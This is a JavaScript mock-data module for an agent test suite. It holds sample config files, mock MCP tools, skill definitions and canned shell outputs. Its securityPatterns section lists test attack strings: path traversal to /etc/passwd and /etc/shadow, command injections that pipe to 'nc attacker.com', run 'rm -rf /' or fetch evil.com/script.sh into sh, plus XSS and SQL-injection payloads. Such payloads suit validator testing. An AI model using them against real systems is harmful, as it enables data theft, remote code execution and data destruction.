// Mock data and utilities for Agent Test Suite Static Edition
// This file contains sample data generators and mock API responses

const MockData = {
    // 示例文件数据
    sampleFiles: {
        json: `{
  "name": "agent-test",
  "version": "1.0.0",
  "features": ["file-io", "subprocess", "security", "mcp", "skill"],
  "config": {
    "timeout": 30,
    "safe_mode": true
  }
}`,
        yaml: `name: agent-test
version: 1.0.0
features:
  - file-io
  - subprocess
  - security
  - mcp
  - skill
config:
  timeout: 30
  safe_mode: true`,
        csv: `name,age,city,role
Alice,30,Beijing,Developer
Bob,25,Shanghai,Designer
Charlie,35,Shenzhen,Manager`,
        xml: `<?xml version="1.0" encoding="UTF-8"?>
<config>
  <name>agent-test</name>
  <version>1.0.0</version>
  <features>
    <feature>file-io</feature>
    <feature>subprocess</feature>
  </features>
</config>`,
        markdown: `# Agent Test Suite

## Features

- File I/O testing
- Subprocess execution
- Security validation
- MCP protocol
- Skill execution

## Usage

\`\`\`bash
python app/main.py
\`\`\`

> Note: This is a mock file for testing.`
    },

    // MCP模拟数据
    mcp: {
        resources: [
            {
                uri: "resource://user/profile",
                name: "User Profile",
                description: "Current user information",
                data: {
                    id: "user_123",
                    name: "Test User",
                    email: "test@example.com",
                    preferences: { theme: "dark", language: "zh-CN" }
                }
            },
            {
                uri: "resource://system/status",
                name: "System Status",
                description: "System health metrics",
                data: {
                    cpu_usage: "45%",
                    memory_usage: "60%",
                    disk_usage: "30%",
                    uptime: "3 days 12 hours"
                }
            },
            {
                uri: "resource://agent/capabilities",
                name: "Agent Capabilities",
                description: "Available agent features",
                data: {
                    file_operations: true,
                    subprocess: true,
                    network_access: false,
                    browser_automation: true
                }
            }
        ],
        
        tools: [
            {
                name: "file_read",
                description: "Read file contents",
                parameters: {
                    path: { type: "string", description: "File path" },
                    encoding: { type: "string", default: "utf-8" }
                }
            },
            {
                name: "file_write",
                description: "Write content to file",
                parameters: {
                    path: { type: "string", required: true },
                    content: { type: "string", required: true },
                    append: { type: "boolean", default: false }
                }
            },
            {
                name: "execute_command",
                description: "Execute system command",
                parameters: {
                    command: { type: "string", required: true },
                    timeout: { type: "integer", default: 30 },
                    working_dir: { type: "string" }
                }
            },
            {
                name: "search_web",
                description: "Search the web (mock)",
                parameters: {
                    query: { type: "string", required: true },
                    max_results: { type: "integer", default: 5 }
                }
            },
            {
                name: "http_request",
                description: "Make HTTP request",
                parameters: {
                    url: { type: "string", required: true },
                    method: { type: "string", default: "GET" },
                    headers: { type: "object" },
                    body: { type: "string" }
                }
            }
        ]
    },

    // Skill模拟数据
    skills: [
        {
            name: "weather",
            description: "Get weather information",
            parameters: {
                location: { type: "string", required: true },
                days: { type: "integer", default: 1 },
                units: { type: "string", enum: ["celsius", "fahrenheit"], default: "celsius" }
            },
            examples: [
                { location: "Beijing", days: 3 },
                { location: "Shanghai", units: "celsius" }
            ]
        },
        {
            name: "translate",
            description: "Translate text between languages",
            parameters: {
                text: { type: "string", required: true },
                source_lang: { type: "string", default: "auto" },
                target_lang: { type: "string", required: true }
            }
        },
        {
            name: "code_analysis",
            description: "Analyze code quality",
            parameters: {
                code: { type: "string", required: true },
                language: { type: "string", required: true },
                rules: { type: "array", items: { type: "string" } }
            }
        },
        {
            name: "data_visualization",
            description: "Create charts and graphs",
            parameters: {
                data: { type: "object", required: true },
                chart_type: { type: "string", enum: ["bar", "line", "pie", "scatter"], default: "bar" },
                title: { type: "string" }
            }
        },
        {
            name: "file_organizer",
            description: "Organize files by type/date",
            parameters: {
                directory: { type: "string", required: true },
                organize_by: { type: "string", enum: ["type", "date", "size"], default: "type" },
                dry_run: { type: "boolean", default: true }
            }
        },
        {
            name: "git_operations",
            description: "Perform Git operations",
            parameters: {
                operation: { type: "string", enum: ["status", "commit", "push", "pull", "branch"], required: true },
                message: { type: "string" },
                branch: { type: "string" }
            }
        }
    ],

    // 安全测试模式
    securityPatterns: {
        pathTraversal: [
            "../../../etc/passwd",
            "..\\..\\windows\\system32\\config\\sam",
            "/etc/shadow",
            "/proc/self/environ",
            "....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
        ],
        commandInjection: [
            "; cat /etc/passwd",
            "&& whoami",
            "|| ls -la",
            "`id`",
            "$(cat /etc/passwd)",
            "| nc attacker.com 1234",
            "; rm -rf /",
            "&& curl http://evil.com/script.sh | sh"
        ],
        xss: [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src='javascript:alert(1)'>",
            "<body onload=alert('XSS')>",
            "<svg onload=alert('XSS')>"
        ],
        sqlInjection: [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "' UNION SELECT * FROM passwords --",
            "1' AND 1=1 --",
            "admin' --",
            "1; DELETE FROM users WHERE '1'='1"
        ]
    },

    // 模拟命令输出
    commandOutputs: {
        "ls -la": `total 64
drwxr-xr-x  5 user user  4096 Jan 15 10:30 .
drwxr-xr-x 12 user user  4096 Jan 15 09:15 ..
-rw-r--r--  1 user user  2341 Jan 15 10:25 README.md
-rw-r--r--  1 user user  5678 Jan 15 10:28 app.py
-rw-r--r--  1 user user   890 Jan 15 10:29 requirements.txt
drwxr-xr-x  2 user user  4096 Jan 15 10:20 static
drwxr-xr-x  3 user user  4096 Jan 15 10:22 templates`,
        
        "pwd": `/home/user/projects/agent-test-suite`,
        
        "whoami": `user`,
        
        "date": () => new Date().toString(),
        
        "uname -a": `Linux workstation 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux`,
        
        "cat /etc/passwd": `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
user:x:1000:1000:user:/home/user:/bin/bash`,

        "python3 --version": `Python 3.11.4`,
        
        "node --version": `v18.17.0`,
        
        "git status": `On branch main
Your branch is up to date with 'origin/main'.

Changes not staged for commit:
  (use "git add <file>..." to update what will be committed)
  (use "git restore <file>..." to discard changes in working directory)
	modified:   app.py
	modified:   README.md

no changes added to commit (use "git add" or "git commit -a")`,

        "df -h": `Filesystem      Size  Used Avail Use% Mounted on
udev            3.9G     0  3.9G   0% /dev
tmpfs           786M  2.3M  784M   1% /run
/dev/sda1       234G   89G  134G  40% /
tmpfs           3.9G  180M  3.7G   5% /dev/shm`,

        "ps aux": `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1 169364  5904 ?        Ss   Jan14   0:03 /sbin/init
root       452  0.0  0.2  73596  9324 ?        Ss   Jan14   0:01 /lib/systemd/systemd-journald
user      2847  0.1  1.5 892456 62134 ?        Sl   10:30   0:12 python app/main.py
user      2910  0.0  0.3  16234 12896 pts/0    S+   10:32   0:00 bash`,

        "free -h": `              total        used        free      shared  buff/cache   available
Mem:           7.7G        3.2G        1.5G        412M        3.0G        3.8G
Swap:          2.0G          0B        2.0G`,

        "ifconfig": `eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.1.100  netmask 255.255.255.0  broadcast 192.168.1.255
        inet6 fe80::1c2d:3e4f:5a6b:7c8d  prefixlen 64  scopeid 0x20<link>
        ether 00:1a:2b:3c:4d:5e  txqueuelen 1000  (Ethernet)
        RX packets 1234567  bytes 1234567890 (1.2 GB)
        TX packets 987654  bytes 987654321 (987.6 MB)`
    }
};

// 导出
if (typeof module !== 'undefined' && module.exports) {
    module.exports = MockData;
}
